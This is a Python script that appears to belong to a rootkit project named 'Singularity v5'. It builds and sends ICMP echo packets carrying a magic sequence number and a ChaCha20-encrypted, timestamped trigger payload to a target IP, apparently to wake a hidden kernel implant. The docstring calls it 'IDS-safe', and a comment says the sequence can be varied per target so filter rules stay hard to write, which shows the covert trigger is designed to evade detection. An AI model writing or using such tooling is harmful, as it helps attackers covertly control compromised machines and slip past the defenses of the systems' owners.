#!/usr/bin/env python3
"""ICMP Encrypted Trigger — Singularity v5
Sends ICMP echo seq=1337 with chacha20-encrypted payload.
Payload on wire: [12B nonce][12B ct] where ct = chacha20("SINGTRIG" + ts_low32, TRIGGER_SECRET).
No plaintext signature — IDS-safe. Timestamp window ±30s (anti-replay).

Secret comes from config.mk TRIGGER_SECRET (must match module build).
"""
import socket, struct, sys, time, os

MAGIC = b'SINGTRIG'
ICMP_ECHO_REQUEST = 8
TS_WINDOW = 30

# Must match config.mk TRIGGER_SECRET (32 bytes)
TRIGGER_SECRET = os.environ.get("TRIGGER_SECRET", "singtrig-dev-secret-32-bytes-ok!").encode()
assert len(TRIGGER_SECRET) == 32, "TRIGGER_SECRET must be exactly 32 bytes"

# seq is config.mk ICMP_MAGIC_SEQ (default 1337); per-target override keeps
# the ICMP filter rule non-trivial
MAGIC_SEQ = int(os.environ.get("ICMP_MAGIC_SEQ", "1337"))


def rotl32(x, n):
    return ((x << n) | (x >> (32 - n))) & 0xffffffff


def chacha_block(state):
    x = list(state)
    def qr(a, b, c, d):
        x[a] = (x[a] + x[b]) & 0xffffffff; x[d] = rotl32(x[d] ^ x[a], 16)
        x[c] = (x[c] + x[d]) & 0xffffffff; x[b] = rotl32(x[b] ^ x[c], 12)
        x[a] = (x[a] + x[b]) & 0xffffffff; x[d] = rotl32(x[d] ^ x[a], 8)
        x[c] = (x[c] + x[d]) & 0xffffffff; x[b] = rotl32(x[b] ^ x[c], 7)
    for _ in range(10):
        qr(0, 4, 8, 12); qr(1, 5, 9, 13); qr(2, 6, 10, 14); qr(3, 7, 11, 15)
        qr(0, 5, 10, 15); qr(1, 6, 11, 12); qr(2, 7, 8, 13); qr(3, 4, 9, 14)
    return [(x[i] + state[i]) & 0xffffffff for i in range(16)]


def chacha20_xor(buf, key, nonce):
    state = [0x61707865, 0x3320646e, 0x79622d32, 0x6b206574]
    state += list(struct.unpack("<8I", key))
    state += [0]
    state += list(struct.unpack("<3I", nonce))
    out = bytearray(buf)
    off = 0
    while off < len(out):
        ks = struct.pack("<16I", *chacha_block(state))
        state[12] = (state[12] + 1) & 0xffffffff
        n = min(64, len(out) - off)
        for i in range(n):
            out[off + i] ^= ks[i]
        off += n
    return bytes(out)


def make_payload():
    nonce = os.urandom(12)
    ts = int(time.time()) & 0xffffffff
    pt = MAGIC + struct.pack(">I", ts)
    ct = chacha20_xor(pt, TRIGGER_SECRET, nonce)
    return nonce + ct


def calculate_checksum(data):
    checksum = 0
    for i in range(0, len(data), 2):
        if i + 1 < len(data):
            checksum += (data[i] << 8) + data[i+1]
        else:
            checksum += data[i] << 8
    checksum = (checksum >> 16) + (checksum & 0xffff)
    checksum += (checksum >> 16)
    return ~checksum & 0xffff


def create_icmp_packet(packet_id, sequence):
    payload = make_payload()
    header = struct.pack('!BBHHH', ICMP_ECHO_REQUEST, 0, 0, packet_id, sequence)
    checksum = calculate_checksum(header + payload)
    header = struct.pack('!BBHHH', ICMP_ECHO_REQUEST, 0, checksum, packet_id, sequence)
    return header + payload


def send_magic_trigger(target_ip, count=3, interval=1.0):
    for i in range(count):
        pid = int(time.time()) & 0xffff
        packet = create_icmp_packet(pid, MAGIC_SEQ)
        s = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_ICMP)
        s.sendto(packet, (target_ip, 0))
        s.close()
        print(f"[+] trigger {i+1}/{count} sent (seq={MAGIC_SEQ}, encrypted payload)")
        if i < count - 1:
            time.sleep(interval)


if __name__ == "__main__":
    if len(sys.argv) < 2:
        print(f"Usage: {sys.argv[0]} <target_ip>")
        sys.exit(1)
    send_magic_trigger(sys.argv[1])
